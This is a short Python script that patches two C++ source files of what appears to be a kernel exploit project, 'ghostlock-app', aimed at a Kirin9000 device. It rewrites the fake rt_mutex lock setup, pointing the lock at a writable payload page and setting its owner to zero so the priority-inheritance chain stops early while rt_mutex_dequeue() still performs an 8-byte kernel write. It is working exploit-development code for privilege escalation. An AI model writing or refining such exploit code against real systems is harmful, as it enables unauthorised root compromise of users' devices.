p1 = r'E:\Kirin9000-43499\ghostlock-app\src\core\route\select_stack_route.cpp'
s = open(p1, encoding='utf-8').read()
old = """                /* L3 of the staged plan: lock = empty_zero_page.  The chain
                 * reads lock->owner (0) and bails out before it ever
                 * dereferences a page-resident fake task; rt_mutex_dequeue()
                 * still erases our stamped node, so the 8-byte write happens
                 * with no fake object in the path. */
                {9, static_cast<uint64_t>(session::g_exploit_session.addresses.
                              data_alias(ghostlock::profile::empty_zero_page())),
                 "lock"},"""
new = """                /* lock keeps pointing at the writable payload page (the erase
                 * itself writes rb_node/rb_leftmost there, so a read-only zero
                 * page would fault).  Termination comes from lock->owner == 0
                 * instead: the chain sees no owner and bails out, while the
                 * requeue rollback still runs rt_mutex_dequeue() -> the write. */
                {9, (session::g_exploit_session.heap.current.fake_lock), "lock"},"""
assert old in s
s = s.replace(old, new, 1)
open(p1, 'w', encoding='utf-8', newline='\n').write(s)

p2 = r'E:\Kirin9000-43499\ghostlock-app\src\core\support\util.cpp'
t = open(p2, encoding='utf-8').read()
old2 = '            put64(p, kernel::LOCK_OFF + 0x18, (session::g_exploit_session.heap.current.fake_task) | 1);'
new2 = ('            /* owner = 0: rt_mutex_owner() returns NULL, so the PI chain\n'
        '             * stops right away and never dereferences a fake task. */\n'
        '            put64(p, kernel::LOCK_OFF + 0x18, 0);')
assert old2 in t
t = t.replace(old2, new2, 1)
open(p2, 'w', encoding='utf-8', newline='\n').write(t)
print('lock -> writable page, lock->owner -> 0')
